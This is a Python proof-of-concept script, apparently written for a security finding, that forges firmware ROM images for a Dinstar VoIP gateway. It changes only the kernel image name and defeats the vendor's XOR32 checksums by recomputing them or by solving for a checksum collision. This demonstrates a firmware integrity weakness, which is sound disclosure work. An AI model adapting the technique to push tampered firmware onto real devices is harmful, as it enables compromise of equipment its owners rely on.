#!/usr/bin/env python3
"""Build the B08-19 PoC ROM images from the vendor ROM (Dinstar C60U 2.60.11.13.4).

All images only touch the kernel partition (TAPR id 2, the uImage at 0x4F194): the 32-byte
image-name field of the uImage header is replaced by an attacker-chosen string.

  1_pristine.rom              untouched vendor image (control)
  2_name_only_nofix.rom       name changed, nothing recomputed -> partition XOR32 mismatch
  3_name_fix_tapr.rom         name changed, TAPR+0x24 (partition XOR32) recomputed, header untouched
  4_name_xor_collision.rom    name changed + uImage header CRC recomputed (still a valid uImage), and
                              the bytes behind the NUL terminator of the name field solved so that the
                              XOR of all changed 4-byte blocks is 0: every stored XOR32 value
                              (TAPR+0x24 and header+0x28) stays exactly as the vendor signed off,
                              although the image content differs.

usage: forge_all.py <vendor.rom> <outdir>
"""
import functools
import hashlib
import os
import struct
import sys
import zlib

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from morr_forge import parse, xor32  # noqa: E402

UI = 0x4F194          # uImage header offset inside the ROM (start of the partition with id 2)
NAME = b'FORGED-B08-19-PoC'


def uimage_hcrc(hdr):
    h = bytearray(hdr)
    h[4:8] = b'\0' * 4
    return zlib.crc32(bytes(h)) & 0xFFFFFFFF


def be(v):
    return struct.pack('>I', v)


def main():
    src, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    d = open(src, 'rb').read()
    hsize, parts = parse(d)
    p2 = [p for p in parts if p['id'] == 2][0]
    assert p2['offset'] == UI
    hdr = d[UI:UI + 64]
    assert struct.unpack_from('>I', hdr, 0)[0] == 0x27051956
    old_name = hdr[32:64]
    assert uimage_hcrc(hdr) == struct.unpack_from('>I', hdr, 4)[0], 'stock uImage hcrc mismatch'
    print('vendor kernel uImage: name=%r hcrc=%08x' % (old_name.rstrip(b'\0'), uimage_hcrc(hdr)))

    def build(new_name, fix_hcrc):
        h = bytearray(hdr)
        h[32:64] = new_name
        if fix_hcrc:
            struct.pack_into('>I', h, 4, uimage_hcrc(h))
        b = bytearray(d)
        b[UI:UI + 64] = h
        return bytes(b)

    def xor_delta(b):
        """XOR of every changed 4-byte block of the partition, seen as little-endian words."""
        seg_old, seg_new = d[UI:UI + 64], b[UI:UI + 64]
        return functools.reduce(lambda x, y: x ^ y,
                                [struct.unpack_from('<I', seg_new, o)[0] ^ struct.unpack_from('<I', seg_old, o)[0]
                                 for o in range(0, 64, 4)])

    images = {}
    images['1_pristine.rom'] = d

    plain = NAME.ljust(32, b'\0')
    images['2_name_only_nofix.rom'] = build(plain, False)

    b3 = bytearray(build(plain, False))
    struct.pack_into('<I', b3, p2['tapr'] + 0x24, xor32(bytes(b3[p2['offset']:p2['offset'] + p2['size']])))
    images['3_name_fix_tapr.rom'] = bytes(b3)

    # 3b: what an attacker really does: recompute every XOR-32 value that covers the changed bytes
    #     (partition checksum TAPR+0x24, partition-header checksum TAPR+0x08, ROM checksum header+0x28)
    b3b = bytearray(build(plain, False))
    old_cks = struct.unpack_from('<I', d, p2['tapr'] + 0x24)[0]
    new_cks = xor32(bytes(b3b[p2['offset']:p2['offset'] + p2['size']]))
    for off in (p2['tapr'] + 0x08, p2['tapr'] + 0x24, 0x28):
        v = struct.unpack_from('<I', b3b, off)[0]
        struct.pack_into('<I', b3b, off, v ^ old_cks ^ new_cks if off != p2['tapr'] + 0x24 else new_cks)
    images['5_name_restamp_xor32.rom'] = bytes(b3b)

    # ---- XOR-collision image: F(x) must be 0, x = 8 free bytes behind the NUL terminator ----
    FREE = range(24, 32)          # name bytes 24..31 (the string ends at byte 17)

    def F(xbits):
        nm = bytearray(plain)
        for i, bit in enumerate(xbits):
            if bit:
                nm[FREE[i // 8]] |= 1 << (i % 8)
        return xor_delta(build(bytes(nm), True))

    f0 = F([0] * 64)
    cols = []
    for i in range(64):
        e = [0] * 64
        e[i] = 1
        cols.append(F(e) ^ f0)
    # Gaussian elimination over GF(2): sum_i x_i * cols[i] = f0   (columns are 32-bit vectors)
    rows = []                      # rows: 32 equations; unknowns 64
    for bit in range(32):
        rows.append([bool(c >> bit & 1) for c in cols] + [bool(f0 >> bit & 1)])
    pivots, r = [], 0
    for col in range(64):
        piv = next((k for k in range(r, 32) if rows[k][col]), None)
        if piv is None:
            continue
        rows[r], rows[piv] = rows[piv], rows[r]
        for k in range(32):
            if k != r and rows[k][col]:
                rows[k] = [a ^ b for a, b in zip(rows[k], rows[r])]
        pivots.append(col)
        r += 1
    if any(not any(row[:64]) and row[64] for row in rows):
        sys.exit('no solution')
    x = [0] * 64
    for i, col in enumerate(pivots):
        x[col] = rows[i][64]
    assert F(x) == 0, 'solver failed'
    nm = bytearray(plain)
    for i, bit in enumerate(x):
        if bit:
            nm[FREE[i // 8]] |= 1 << (i % 8)
    images['4_name_xor_collision.rom'] = build(bytes(nm), True)

    for n, b in images.items():
        with open(os.path.join(out, n), 'wb') as f:
            f.write(b)
        _, ps = parse(b)
        bad = [q['id'] for q in ps if xor32(b[q['offset']:q['offset'] + q['size']]) != q['cks']]
        badh = [q['id'] for q in ps if xor32(b[q['tapr']:q['tapr'] + 0x2c]) != 0x52504174]
        changed = sum(1 for a, c in zip(d, b) if a != c)
        h = b[UI:UI + 64]
        print('%-28s sha256=%s size=%d changed_bytes=%d xor_delta(kernel hdr blocks)=%08x '
              'uImage(hcrc_ok=%s name=%r) TAPR_data_mismatch=%s TAPR_hdr_mismatch=%s rom_checksum_field=%08x body_xor32=%08x'
              % (n, hashlib.sha256(b).hexdigest()[:16], len(b), changed, xor_delta(b),
                 uimage_hcrc(h) == struct.unpack_from('>I', h, 4)[0], bytes(h[32:64]).split(b'\0')[0],
                 bad or 'none', badh or 'none', struct.unpack_from('<I', b, 0x28)[0], xor32(b[0x8c:])))


if __name__ == '__main__':
    main()
